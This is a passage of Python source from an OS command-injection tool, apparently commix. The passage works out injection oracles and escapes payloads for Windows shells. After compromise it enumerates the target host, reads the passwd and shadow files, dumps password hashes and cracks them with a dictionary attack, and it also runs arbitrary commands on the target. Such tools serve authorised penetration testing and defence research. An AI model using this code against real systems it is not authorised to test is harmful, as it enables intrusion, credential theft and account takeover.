    if re.match(r"\A\w+\Z", candidate) and usable(candidate, false_raw, true_raw, changed_false, false_steady):
      return "--not-string=" + quoted_value(candidate)

  """
  Nothing the page says on its own tells the two apart, so the markup it says it in is tried.

  A page that lists its own source carries the words of both answers as text and differs only in
  which of them it rendered - so the tag around the difference is the difference, and quoting it is
  what makes the answer nameable at all.
  """
  for option, page, other, on_true, steady in (("--string", true_raw, false_raw, True, true_steady),
                                               ("--not-string", false_raw, true_raw, False, false_steady)):
    for _, i1, i2, j1, j2 in opcodes:
      found = unique_around(page, other, *((j1, j2) if on_true else (i1, i2)))
      # Held to what the answer changed here too, not to what the page moves on its own.
      if found and found.strip() in steady:
        return option + "=" + quoted_value(found)
  return ""

"""
The option that says which answer is which on this target, for the finding to be reported with.
"""
def boolean_oracle_hint(technique):
  if technique != settings.INJECTION_TECHNIQUE.BOOLEAN_BASED:
    return ""
  # Said only where the run worked it out for itself: a run that was already given one is being
  # told what it told us.
  if boolean_oracle_given():
    return ""
  return inferred_boolean_oracle()

# Check if a GraphQL document, which is a body that names an operation and carries a selection set.
def is_GraphQL_check(parameter):
  try:
    return bool(re.search(settings.GRAPHQL_RECOGNITION_REGEX, parameter.replace(settings.INJECT_TAG, "")))
  except (ValueError, TypeError):
    return False

"""
The boundary a multipart body is written with, read off its first line ("--" and the boundary).
"""
def multipart_boundary(body):
  first = (body or "").lstrip().split("\n", 1)[0].strip()
  return first[2:] if first.startswith("--") and len(first) > 2 else ""

# Check if valid SOAP/XML
def is_XML_check(parameter):
  try:
    if re.search(settings.XML_RECOGNITION_REGEX, parameter):
      return True
  except ValueError:
    return False

#Check if INJECT_TAG is enclosed in quotes (in json data)
def check_quotes_json_data(data):
  if not json.dumps(settings.INJECT_TAG) in data:
    data = data.replace(settings.INJECT_TAG, json.dumps(settings.INJECT_TAG))
  return data

"""
A number, 'true', 'false' or 'null' the marker was written after (e.g. '{"id":1*}'), as the string it is tested as.
"""
def quote_marked_json_values(data, prefix=""):
  if settings.ASTERISK_MARKER not in data or not data.lstrip().startswith(("{", "[")):
    return data
  def _quoted(match):
    value = match.group(0)
    if settings.ASTERISK_MARKER in value and re.search(settings.JSON_SCALAR_REGEX, value.replace(settings.ASTERISK_MARKER, "")):
      return "\"" + prefix + value + "\""
    return value
  # A string is matched first, so that nothing inside one is taken for a value.
  return re.sub(r'"(?:[^"\\]|\\.)*"|[^\s,:\[\]{}"]+', _quoted, data)

"""
A marker written in place of a JSON value (e.g. '{"id":*}'), as the string that holds it, so that every request carries a body that can be read.
"""
def quote_lone_json_markers(data):
  marker = settings.CUSTOM_INJECTION_MARKER_CHAR
  if not isinstance(data, str) or marker not in data or not data.lstrip().startswith(("{", "[")):
    return data
  # A string is matched first here too: a marker inside one is where it should be already.
  quoted = re.sub(r'"(?:[^"\\]|\\.)*"|[^\s,:\[\]{}"]+', lambda match: "\"" + marker + "\"" if match.group(0) == marker else match.group(0), data)
  try:
    json.loads(quote_marked_json_values(quoted.replace(marker, settings.ASTERISK_MARKER)))
  except ValueError:
    return data
  return quoted

# Check if valid JSON
def is_JSON_check(parameter):
  try:
    # Attempt to load the JSON string
    json.loads(quote_marked_json_values(parameter).replace(settings.INJECT_TAG,""))
    settings.IS_VALID_JSON = True
    return settings.IS_VALID_JSON
  except json.JSONDecodeError as err_msg:
    # Handle JSONDecodeError and identify common issues
    if settings.IS_JSON and not settings.IS_VALID_JSON:
      error_str = str(err_msg)
      if "No JSON object could be decoded" in error_str:
          err_msg = "JSON is invalid. No valid JSON object found."
      elif "Expecting" in error_str and any(_ in error_str for _ in ("value", "delimiter")):
          err_msg = "JSON parsing error: " + error_str + ". Check for missing commas, colons, or improperly escaped characters."
      elif "Expecting" in error_str and "end of data" in error_str:
          err_msg = "JSON parsing error: " + error_str + ". Check for extra commas or missing closing brackets."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)


# Process with JSON data
def process_data(data_type, http_request_method):
  while True:
    info_msg = str(data_type) + " data found in " + str(http_request_method) + " body."
    message = info_msg
    message += " Do you want to process it? [Y/n] "
    process = common.read_input(message, default="Y", check_batch=True)
    if process in settings.CHOICE_YES:
      return True
    elif process in settings.CHOICE_NO:
      settings.IGNORE_USER_DEFINED_POST_DATA = True
      return False
    elif process in settings.CHOICE_QUIT:
      raise SystemExit()
    else:
      common.invalid_option(process)
      pass

"""
Check for similarity in provided parameter name and value.
"""
def check_similarities(all_params):
  if settings.IS_JSON:
    try:
      placeholder = "".join(random.sample(string.ascii_uppercase, k=6))
      flat = flatten(json.loads(','.join(all_params), object_pairs_hook=OrderedDict))
      modified = False
      for param in flat:
        if isinstance(flat[param], str):
          if flat[param] in param:
            flat[param] = flat[param] + settings.RANDOM_TAG
            modified = True
          if settings.SINGLE_WHITESPACE in flat[param]:
            flat[param] = flat[param].replace(settings.SINGLE_WHITESPACE, placeholder)
            modified = True
      if modified:
        all_params = [x.replace(settings.SINGLE_WHITESPACE, "").replace(placeholder, settings.SINGLE_WHITESPACE) for x in json.dumps(flat).split(", ")]
    except Exception:
      pass
  else:
    for param in range(0, len(all_params)):
      if settings.IS_XML:
        if re.findall(r'>(.*)</', all_params[param]):
          if re.findall(r'>(.*)</', all_params[param])[0] in re.findall(r'</(.*)>', all_params[param])[0]:
            # Marked in front of the closing tag rather than rebuilt, so the opening tag keeps its attributes.
            closing = all_params[param].rfind("</")
            all_params[param] = all_params[param][:closing] + settings.RANDOM_TAG + all_params[param][closing:]
      else:
        if re.findall(r'(.*)=', all_params[param]) == re.findall(r'=(.*)', all_params[param]):
          parameter_name = ''.join(re.findall(r'=(.*)', all_params[param]))
          if parameter_name:
            all_params[param] = parameter_name + "=" + parameter_name + settings.RANDOM_TAG
        elif re.findall(r'=(.*)', all_params[param])[0] in re.findall(r'(.*)=', all_params[param])[0]:
          parameter_name = ''.join(re.findall(r'(.*)=', all_params[param]))
          parameter_value = ''.join(re.findall(r'=(.*)', all_params[param]))
          all_params[param] = parameter_name + "=" + parameter_value + settings.RANDOM_TAG

  all_params = [str(x) for x in all_params if x is not None]
  return all_params

"""
What this run has already seen the output made of.

A command's output is not a random string. The same bytes come back again and again - the slashes
of a path, the digits of an id, the letters of a name - and a byte bisected out of the whole pool
every time pays no attention to any of that: the last character of an output costs what the first
one did. Kept here, the next byte is asked about against the ones before it, and the pool is only
fallen back on where they have nothing to say.

Held per extraction rather than for the run, so it is handed to whatever is reading rather than
kept in 'settings' - two outputs read one after another are not made of the same bytes.
"""
def new_observed_characters():
  return {"frequency": {}, "count": 0, "lock": threading.Lock()}

"""
One more byte of the output, now that it is known.
"""
def record_observed_character(seen, ordinal):
  if ordinal is None:
    return
  with seen["lock"]:
    seen["frequency"][ordinal] = seen["frequency"].get(ordinal, 0) + 1
    seen["count"] = seen["count"] + 1

"""
The bytes seen so far, where halving them says more than halving the pool - which it does once
enough of them have answered to be worth generalising from, while the set is still the smaller of
the two, and while the output is repeating itself enough for the guess to be worth its cost.

Nothing read from here is believed on its own: every technique asking confirms what it finds with
an equality question of its own, so a guess that was wrong costs that question and no correctness.

The lock is for '--threads', which has several positions being read at once.
"""
def narrowed_characters(seen):
  with seen["lock"]:
    if (seen["count"] < settings.NARROWING_MIN_OBSERVED
        or len(seen["frequency"]) > settings.NARROWING_MAX_SET_SIZE
        or seen["count"] < len(seen["frequency"]) * settings.NARROWING_MIN_REPEAT_RATIO):
      return None
    return sorted(seen["frequency"])

"""
Generate a character pool for time‑related command injection techniques
"""
"""
A command written into a cmd.exe payload, with the one character that shell reads as its own left
as the command's.

cmd.exe takes a '^' for its own escape and drops it, so a command carrying one ran without it and
what came back was reported as the command's own answer: 'echo a^b' arrived as 'ab', which is a
wrong answer rather than a missing one. Doubled, it reaches the command as the character it was -
measured against a cmd.exe, one doubling is exactly what a single pass of its unescaping takes off,
and a command carrying none is untouched.

Not done where a script is rewriting the payload: the one that spells a payload in carets collapses
a double back to a single, which would undo this and leave the command shorter than it was written.
"""
def caret_escaped(cmd):
  if any(settings.TAMPER_SCRIPTS.values()):
    return cmd
  return cmd.replace(settings.WIN_ESCAPE, settings.WIN_ESCAPE * 2)

"""
Held to the bytes a payload can name, where naming the character is how the asking is done.

Only a printable byte can be written into a comparison as itself, so a pool that reaches past them
is a pool whose far end cannot be asked about at all - and a question that cannot be asked is worse
than one not asked, the search reading the silence as an answer.
"""
def _nameable(pool):
  if not ordinal_unavailable():
    return pool
  """
  Two printable characters are left out, each only where the reading in use cannot ask about it.

  A '^' asked about on its own is the only thing between the brackets, where it negates the set
  rather than standing in it - and there is no second spelling of it that means the one character.
  That is the set reading, which is what a pipe gets, having no variable to name the byte out of;
  every other boundary names the character itself, and names that one as readily as any. A '-' is
  left out wherever the run is keeping one out of its payloads, naming it being what it cannot do.
  """
  asked_as_a_set = current_separator() in ("|", "||")
  return [ordinal for ordinal in pool if byte_literal(ordinal) is not None
          and not (asked_as_a_set and ordinal == ord("^"))
          and not (dashless() and ordinal == ord("-"))]

def generate_char_pool(num_of_chars):
  if menu.options.charset:
    return _nameable([ord(c) for c in menu.options.charset])

  if num_of_chars == 1:
    return _nameable(list(settings.CHAR_POOL_SINGLE))

  return _nameable(list(settings.CHAR_POOL_MULTI))
  
"""
Print powershell version
"""
def print_ps_version(ps_version, filename, newline_first):
  ps_version = "".join(str(p) for p in ps_version).strip()
  if settings.VERBOSITY_LEVEL == 0 and newline_first:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  # A version has a number in it, so an answer without one means the command never ran. Taken as a
  # version it leaves PowerShell marked as available, and every payload needing it quietly weakens.
  if not re.search(r"\d", ps_version):
    warn_msg = "Failed to identify the version of Powershell, "
    warn_msg += "which means some payloads or injection techniques may fail."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.PS_ENABLED = False
    ps_check_failed()
    return
  settings.PS_ENABLED = True
  # Output PowerShell's version number
  info_msg = "Powershell version: " + ps_version
  settings.print_data_to_stdout(settings.print_retrieved_data("Powershell version", ps_version))
  logs.add_line(filename, info_msg, group="info")
  logs.report_set_info("powershell_version", ps_version)

"""
Print hostname
"""
def print_hostname(shell, filename, newline_first):
  if shell:
    if settings.VERBOSITY_LEVEL == 0 and newline_first:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
    info_msg = "Hostname: " +  str(shell)
    settings.print_data_to_stdout(settings.print_retrieved_data("Hostname", shell))
    logs.add_line(filename, info_msg, group="info")
    logs.report_set_info("hostname", str(shell))
  else:
    warn_msg = "Failed to identify the hostname."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Print current user info
"""
def print_current_user(cu_account, filename, newline_first):
  if cu_account:
    if settings.VERBOSITY_LEVEL == 0 and newline_first:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
    info_msg = "Current user: " +  str(cu_account)
    settings.print_data_to_stdout(settings.print_retrieved_data("Current user", cu_account))
    logs.add_line(filename, info_msg, group="info")
    logs.report_set_info("current_user", str(cu_account))
  else:
    warn_msg = "Failed to fetch the current user."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Print current user privs
"""
def print_current_user_privs(shell, filename, newline_first):
  if not shell:
    warn_msg = "Failed to fetch the current user's privileges."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return
  priv = "True"
  if (settings.TARGET_OS == settings.OS.WINDOWS and not "Admin" in shell) or \
     (settings.TARGET_OS != settings.OS.WINDOWS and shell != "0"):
    priv = "False"

  if settings.VERBOSITY_LEVEL == 0 and newline_first:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)

  info_msg = "Current user has elevated privileges: " +  str(priv)
  settings.print_data_to_stdout(settings.print_retrieved_data("Current user has elevated privileges", priv, quoted=False))
  logs.add_line(filename, info_msg, group="info")
  logs.report_set_info("current_user_elevated_privileges", priv == "True")
"""
Print OS info
"""
def print_os_info(target_os, target_arch, filename, newline_first):
  if target_os and target_arch:
    if settings.VERBOSITY_LEVEL == 0 and newline_first:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
    info_msg = "Operating system: " +  str(target_os) + settings.SINGLE_WHITESPACE + str(target_arch)
    settings.print_data_to_stdout(settings.print_retrieved_data("Operating system", str(target_os) + settings.SINGLE_WHITESPACE + str(target_arch)))
    logs.add_line(filename, info_msg, group="info")
    logs.report_set_info("operating_system", str(target_os) + settings.SINGLE_WHITESPACE + str(target_arch))
  else:
    warn_msg = "Failed to fetch target operating system information."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Whether this technique reads its answer a piece at a time, rather than off the response it already has.

What it costs is what makes it worth naming: a value read this way spends a length and a byte for
every character, and several of them asked for in a row are otherwise a run of identical lines with
nothing to say which value each one is working on.
"""
def incremental_retrieval(technique):
  return technique in (settings.INJECTION_TECHNIQUE.BOOLEAN_BASED,
                       settings.INJECTION_TECHNIQUE.TIME_BASED,
                       settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED)

"""
Print enumeration info msgs
"""
class print_enumenation():
  # What is about to be asked of the target, named the way the answer will be labelled.
  def _fetching(self, what):
    settings.print_data_to_stdout(settings.print_info_msg("Fetching the " + what + "."))

  # One of several values behind a single heading, named only where each is fetched separately.
  def fetching_part(self, what, technique):
    if incremental_retrieval(technique):
      self._fetching(what)

  # Say the powershell version is being fetched.
  def ps_version_msg(self):
    self._fetching("powershell version")

  # Say the hostname is being fetched.
  def hostname_msg(self):
    self._fetching("hostname")

  # Say the current user is being fetched.
  def current_user_msg(self):
    self._fetching("current user")

  # Say the current user's privileges are being fetched.
  def check_privs_msg(self):
    self._fetching("current user's privileges")

  # Say the target operating system is being fetched.
  def os_info_msg(self):
    self._fetching("target operating system")

  # Say the operating system users are being fetched.
  def print_users_msg(self):
    self._fetching("operating system users")

  # Say the users' password hashes are being fetched.
  def print_passes_msg(self):
    self._fetching("operating system users' password hashes")

  # Not a fetch: the command is the user's own, and it is named rather than described.
  def print_single_os_cmd_msg(self, cmd):
    info_msg =  "Executing operating system command: '" + cmd + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Classify a uid into a human-readable privilege label, mirroring '/etc/passwd' conventions.
"""
def classify_uid(uid):
  uid = int(uid)
  if uid == 0:
    return "root user"
  elif 0 < uid < 99:
    return "system user"
  elif 99 <= uid <= 65534:
    if uid in (99, 60001, 65534):
      return "anonymous user"
    elif uid == 60002:
      return "non-trusted user"
    else:
      return "regular user"
  return ""

def passwd_entries(text):
  """
  The accounts of a password file, as (name, uid, home directory), from one 'name:uid:home' for each.
  A page may have folded the line breaks into spaces, so an account ends where the next one starts.

  >>> passwd_entries("root:0:/root\\nsvc:998:\\nbob:1001:/home/bob smith")
  [('root', '0', '/root'), ('svc', '998', ''), ('bob', '1001', '/home/bob smith')]
  >>> passwd_entries("root:0:/root svc:998: bob:1001:/home/bob smith") == passwd_entries("root:0:/root\\nsvc:998:\\nbob:1001:/home/bob smith")
  True
  >>> passwd_entries("root:0:/root +::"), passwd_entries("no such file")
  ([('root', '0', '/root')], [])
  """
  entry = r"(?<!\S)([^\s:]+):(\d+):(.*?)(?=\s+[^\s:]+:\d*:|[ \t\r]*$)"
  return [(name, uid, home.strip()) for name, uid, home in re.findall(entry, text, re.MULTILINE)]

"""
Print users enumeration: a bare '* name' list, plus a per-user privileges section when requested.
"""
def print_users(sys_users, filename, newline_first, separator, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter):

  # Windows users enumeration.
  if settings.TARGET_OS == settings.OS.WINDOWS:
    try:
      denied = any(phrase.lower() in str(sys_users).lower() for phrase in settings.WIN_ACCESS_DENIED)
      if sys_users and not denied:
        sys_users = "".join(str(p) for p in sys_users).strip()
        sys_users_list = re.findall(r"(.*)", sys_users)
        sys_users_list = "".join(str(p) for p in sys_users_list).strip()
        sys_users_list = ' '.join(sys_users_list.split())
        sys_users_list = sys_users_list.split()
        # Output that parsed to nothing is not a list of users, and saying nothing at all about it
        # reads as though the enumeration had simply found none.
        if len(sys_users_list) == 0:
          no_user_enumeration_permission()
        else:
          if settings.VERBOSITY_LEVEL == 0 and newline_first:
            settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
          info_msg = "Operating system"
          info_msg += " user" + ('s', '')[len(sys_users_list) == 1]
          info_msg += " [" + str(len(sys_users_list)) + "]:"
          settings.print_data_to_stdout(info_msg)
          logs.add_line(filename, info_msg, group="users")
          for name in sys_users_list:
            user_line = "[*] '" + name + "'"
            settings.print_data_to_stdout(user_line)
            logs.add_line(filename, user_line, group="users")
            logs.report_add_enumeration("users", name)
      else:
        no_user_enumeration_permission()
    except TypeError:
      pass
    except IndexError:
      no_user_enumeration_permission()
      pass

  # Unix-like users enumeration.
  else:
    try:
      if sys_users:
        sys_users = "".join(str(p) for p in sys_users).strip()
        parsed_users = passwd_entries(sys_users)
        # Check for appropriate '/etc/passwd' format.
        if not parsed_users:
          warn_msg = "It seems '" + settings.PASSWD_FILE + "' file is "
          warn_msg += "not in the appropriate format. Thus, exporting it as a text file."
          settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
          settings.print_data_to_stdout(sys_users)
          logs.add_line(filename, "      " + sys_users, group="users")
        else:
          if settings.VERBOSITY_LEVEL == 0 and newline_first:
            settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
          info_msg = "Operating system"
          info_msg += " user" + ('s', '')[len(parsed_users) == 1]
          info_msg += " [" + str(len(parsed_users)) + "]:"
          settings.print_data_to_stdout(info_msg)
          logs.add_line(filename, info_msg, group="users")
          for name, _, _ in parsed_users:
            logs.report_add_enumeration("users", name)
            user_line = "[*] '" + name + "'"
            settings.print_data_to_stdout(user_line)
            logs.add_line(filename, user_line, group="users")

          # Per-user privileges, only when explicitly requested.
          if menu.options.privileges:
            fetch_msg = "Fetching the operating system users' privileges."
            settings.print_data_to_stdout(settings.print_info_msg(fetch_msg))
            info_msg = "Operating system"
            info_msg += " user" + ('s', '')[len(parsed_users) == 1]
            info_msg += "' privileges [" + str(len(parsed_users)) + "]:"
            settings.print_data_to_stdout(info_msg)
            logs.add_line(filename, info_msg, group="privileges")
            table_rows = []
            for name, uid, homedir in parsed_users:
              label = classify_uid(uid)
              privileged = int(uid) == 0
              logs.report_add_enumeration("privileges", {"name": name, "uid": uid, "home_directory": homedir, "type": label, "privileged": privileged})
              table_rows.append([name, uid, homedir, privileged])
            privileges_table = settings.render_table(["Username", "UID", "Home Directory", "Privileged"], table_rows)
            settings.print_data_to_stdout(privileges_table)
            logs.add_line(filename, privileges_table, group="privileges")
      else:
        warn_msg = "It seems you do not have permission "
        warn_msg += "to read the contents of the file '" + settings.PASSWD_FILE + "'."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    except TypeError:
      pass
    except IndexError:
      warn_msg = "Some kind of WAF/IPS probably blocks the attempt to read '"
      warn_msg += settings.PASSWD_FILE + "' to enumerate operating system users."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      pass

"""
Print users enumeration.
"""
def print_passes(sys_passes, filename, newline_first, interpreter):
  if sys_passes:
    sys_passes = "".join(str(p) for p in sys_passes).strip()
    sys_passes = sys_passes.replace(settings.SINGLE_WHITESPACE, settings.END_LINE.LF).split()
    if len(sys_passes) != 0 :
      if settings.VERBOSITY_LEVEL == 0 and newline_first:
        settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
      """
      Worked out before the count is announced. Most accounts carry no hash - a '*' or a '!' where
      one would be - and those lines are not printed, so counting every line read gave a heading of
      forty-five above a list of two.
      """
      usable = []
      malformed = False
      for line in sys_passes:
        fields = line.split(":") if ":" in line else []
        if len(fields) < 2:
          malformed = malformed or bool(line)
          continue
        if "*" not in fields[1] and "!" not in fields[1] and fields[1] != "":
          usable.append((fields[0], fields[1]))
      if malformed:
        warn_msg = "It seems '" + settings.SHADOW_FILE + "' file is not "
        warn_msg += "in the appropriate format. Thus, exporting it as a text file."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      info_msg = "Operating system"
      info_msg += " user" + ('s', '')[len(usable) == 1]
      info_msg += " password hashes [" + str(len(usable)) + "]:"
      settings.print_data_to_stdout(info_msg)
      logs.add_line(filename, info_msg, group="passwords")
      for username, digest in usable:
        logs.report_add_enumeration("passwords", {"username": username, "hash": digest})
        user_line = "[*] " + username + " [1]:"
        hash_line = "    password hash: " + digest
        settings.print_data_to_stdout(user_line)
        settings.print_data_to_stdout(hash_line)
        logs.add_line(filename, user_line, group="passwords")
        logs.add_line(filename, hash_line, group="passwords")
      crack_passwords(usable, filename)
    else:
      warn_msg = "Unable to retrieve the password hashes for the operating system users."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  else:
    warn_msg = "Unable to retrieve the password hashes for the operating system users."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Write the recognized hashes to a local temporary file, 'user:hash' one per line, the same way the
dictionary attack below is about to read a wordlist - something to hand a dedicated tool instead.
"""
def store_hashes_to_file(usable):
  handle, path = tempfile.mkstemp(prefix=settings.APPLICATION, suffix=".txt")
  with os.fdopen(handle, "w") as f:
    for username, digest in usable:
      f.write(username + ":" + digest + settings.END_LINE.LF)
  info_msg = "Writing hashes to a temporary file '" + path + "'."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  modes = sorted(set(crypt_algos.hashcat_mode(crypt_algos.recognize(digest)) for _, digest in usable) - {None})
  if modes:
    info_msg = "The stored hashes can be cracked with a dedicated tool (e.g. "
    info_msg += ", ".join("'hashcat -m " + str(mode) + "'" for mode in modes) + ")."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Which dictionary file the attack below reads its candidate words from - the bundled one by
default, or a path of the user's own.
"""
def choose_wordlist():
  # Printed, not folded into the input() prompt below - see the matching note in
  # choose_web_root_candidates().
  question = "What dictionary do you want to use?"
  options = (
    "[1] Default dictionary file '" + settings.PASSWORDS_TXT_FILE + "' (press Enter)",
    "[2] Custom dictionary file",
  )
  settings.print_data_to_stdout(Style.BRIGHT + question + Style.RESET_ALL)
  for option in options:
    settings.print_data_to_stdout(Style.BRIGHT + option + Style.RESET_ALL)
  choice = resolve_menu_choice(question + " " + " ".join(options), "> ", "1")
  if choice == "2":
    path = common.read_input("What's the custom dictionary's location? ", default="", check_batch=True)
    if path and os.path.isfile(path):
      return path
    warn_msg = "The specified dictionary file was not found. Using the default dictionary instead."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  return settings.PASSWORDS_TXT_FILE

"""
Dictionary-based attack against the password hashes '--passwords' just retrieved - offered the same
way and in the same order every time: store to a file first, then (by default) crack, choose a
dictionary, optionally add common suffixes, then try every word (plus suffix) against every hash of
a format commix can compute, word-major so one pass serves every hash sharing that format at once.
"""
def crack_passwords(usable, filename):
  if not usable:
    return

  store_msg = "Do you want to store hashes to a temporary file for eventual further processing with other tools? [y/N] "
  if common.read_input(store_msg, default="N", check_batch=True) in settings.CHOICE_YES:
    store_hashes_to_file(usable)

  # Defaults to skipping under '--batch' on a bulk scan - a dictionary attack repeated unattended
  # over every target in a list is a cost worth asking about, not assuming, the way a single run is.
  crack_default = "N" if settings.MULTI_TARGETS else "Y"
  crack_msg = "Do you want to crack them via a dictionary-based attack? [" + ("y/N" if settings.MULTI_TARGETS else "Y/n") + "] "
  if common.read_input(crack_msg, default=crack_default, check_batch=True) not in settings.CHOICE_YES:
    return

  recognized = {}
  unsupported = set()
  for username, digest in usable:
    fmt = crypt_algos.recognize(digest)
    if fmt is None:
      continue
    if fmt in crypt_algos.CRACKABLE:
      recognized.setdefault(fmt, []).append((username, digest))
    else:
      unsupported.add(fmt)

  if unsupported:
    for fmt in sorted(unsupported):
      mode = crypt_algos.hashcat_mode(fmt)
      warn_msg = "A '" + fmt + "' hash was found that cannot be cracked with the built-in dictionary attack"
      warn_msg += (" (use e.g. 'hashcat -m " + str(mode) + "')") if mode else ""
      warn_msg += "."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

  if not recognized:
    warn_msg = "No clear password(s) found."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return

  for fmt in recognized:
    info_msg = "Using hash method '" + fmt + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  wordlist_path = choose_wordlist()
  words = common.load_list_from_file(wordlist_path, "wordlist")

  suffixes = [""]
  suffix_msg = "Do you want to use common password suffixes? (slow!) [y/N] "
  if common.read_input(suffix_msg, default="N", check_batch=True) in settings.CHOICE_YES:
    suffixes += list(settings.COMMON_PASSWORD_SUFFIXES)

  cracked = {}
  for fmt, items in recognized.items():
    pending = list(items)
    info_msg = "Starting dictionary-based cracking ('" + fmt + "')."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    tried = 0
    for suffix in suffixes:
      if not pending:
        break
      for word in words:
        if not pending:
          break
        candidate = word + suffix
        tried += 1
        if settings.VERBOSITY_LEVEL == 0 and tried % 15 == 0:
          settings.print_data_to_stdout(".")
        for item in list(pending):
          username, digest = item
          if crypt_algos.crack_candidate(digest, candidate):
            cracked[item] = candidate
            pending.remove(item)
            info_msg = "Cracked password '" + candidate + "' for user '" + username + "'."
            settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_bold_info_msg(info_msg))
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)

  if cracked:
    info_msg = "Cracked " + str(len(cracked)) + " password" + ('s', '')[len(cracked) == 1] + ":"
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    for (username, digest), password in cracked.items():
      user_line = "[*] " + username + " [1]:"
      hash_line = "    password hash: " + digest
      pass_line = "    clear-text password: " + password
      settings.print_data_to_stdout(user_line)
      settings.print_data_to_stdout(hash_line)
      settings.print_data_to_stdout(pass_line)
      logs.add_line(filename, user_line, group="passwords")
      logs.add_line(filename, hash_line, group="passwords")
      logs.add_line(filename, pass_line, group="passwords")
      logs.report_add_enumeration("passwords", {"username": username, "hash": digest, "password": password})
  else:
    warn_msg = "No clear password(s) found."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Run the standard enumeration checks via the given execute_cmd(cmd) -> output callback - the shared logic behind any module's own enumeration entry point (see shellshock.py).
"""
def run_enumeration(execute_cmd, filename, url):
  ran = False

  if menu.options.sys_info:
    ran = True
    print_enumenation().os_info_msg()
    target_os = execute_cmd(settings.RECOGNISE_OS)
    target_arch = None
    if target_os:
      # Only a Linux kernel has a distribution name to add to it, the way 'system_information()'
      # reads the two apart. The architecture, and the answer itself, belong to every kernel alike -
      # asked for inside that name, a target answering anything else ('Darwin', 'FreeBSD', 'SunOS')
      # had its architecture left unread and nothing said about it at all, not even that the fetch
      # had failed.
      if target_os == "Linux":
        distro_name = execute_cmd(settings.DISTRO_INFO)
        if distro_name:
          target_os = target_os + settings.SINGLE_WHITESPACE + distro_name
      target_arch = execute_cmd(settings.RECOGNISE_HP)
      set_target_arch(target_arch)
    print_os_info(target_os, target_arch, filename, False)

  if menu.options.current_user:
    ran = True
    print_enumenation().current_user_msg()
    shell = execute_cmd(settings.CURRENT_USER)
    if shell:
      print_current_user(shell, filename, False)

  if menu.options.hostname:
    ran = True
    print_enumenation().hostname_msg()
    shell = execute_cmd(settings.HOSTNAME)
    if shell:
      print_hostname(shell, filename, False)

  if menu.options.is_root:
    ran = True
    print_enumenation().check_privs_msg()
    cmd = remove_parenthesis(''.join(re.findall(r"\$(.*)", settings.IS_ROOT)))
    shell = execute_cmd(cmd)
    if shell:
      print_current_user_privs(shell, filename, False)

  if menu.options.users:
    ran = True
    print_enumenation().print_users_msg()
    cmd = remove_command_substitution(settings.SYS_USERS)
    shell = execute_cmd(cmd)
    if shell:
      print_users(shell, filename, False, None, None, cmd, None, None, None, None, url, None, interpreter=False)

  if menu.options.passwords:
    ran = True
    print_enumenation().print_passes_msg()
    cmd = remove_command_substitution(settings.SYS_PASSES)
    shell = execute_cmd(cmd)
    if shell:
      print_passes(shell, filename, False, interpreter=False)

  if ran:
    settings.ENUMERATION_DONE = True

"""
Run the single --os-cmd execution via the given execute_cmd(cmd) -> output callback.
"""
def run_single_os_cmd(execute_cmd, filename):
  cmd = menu.options.os_cmd
  print_enumenation().print_single_os_cmd_msg(cmd)
  settings.USER_TYPED_CMD = cmd
  try:
    shell = execute_cmd(uncommented_cmd(cmd))
  finally:
    settings.USER_TYPED_CMD = None
  print_single_os_cmd(cmd, shell, filename)

"""
Print single OS command
"""
def print_single_os_cmd(cmd, output, filename):
  # One character is an answer too - 'echo A' was reported as having returned nothing.
  if len(output) > 0:
    settings.print_data_to_stdout(settings.print_retrieved_data("Execution output", output))
    logs.executed_command(filename, cmd, output)
  else:
    err_msg = common.invalid_cmd_output(cmd)
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    if menu.options.abort_on_empty:
      raise SystemExit(settings.EXIT_FAILURE)

"""
Quote provided cmd
"""
def quoted_cmd(cmd):
  cmd = "\"" + cmd + "\""
  return cmd

# A path as one literal argument: inside double quotes the shell would still expand '$' and backticks.
def quoted_path(path):
  for char in ("\\", "\"", "$", "`"):
    path = path.replace(char, "\\" + char)
  return "\"" + path + "\""

"""
A Windows path as one argument: a PowerShell command reads it inside single quotes (one written as
two), and 'certutil' inside double ones - a path with a space in it is otherwise two arguments.
"""
def win_powershell_path(path):
  return "'" + path.replace("\\", "\\\\").replace("'", "''") + "'"

def win_cmd_path(path):
  return "\"" + path.replace("\\", "\\\\") + "\""

"""
Escape file content for a double-quoted "printf" argument.
"""
def escape_file_content(content):
  # Read twice on the target, by the shell's double quotes and then by printf, so doubled twice.
  content = content.replace("\\", "\\\\\\\\")
  content = content.replace("\"", "\\\"")
  content = content.replace("$", "\\$")
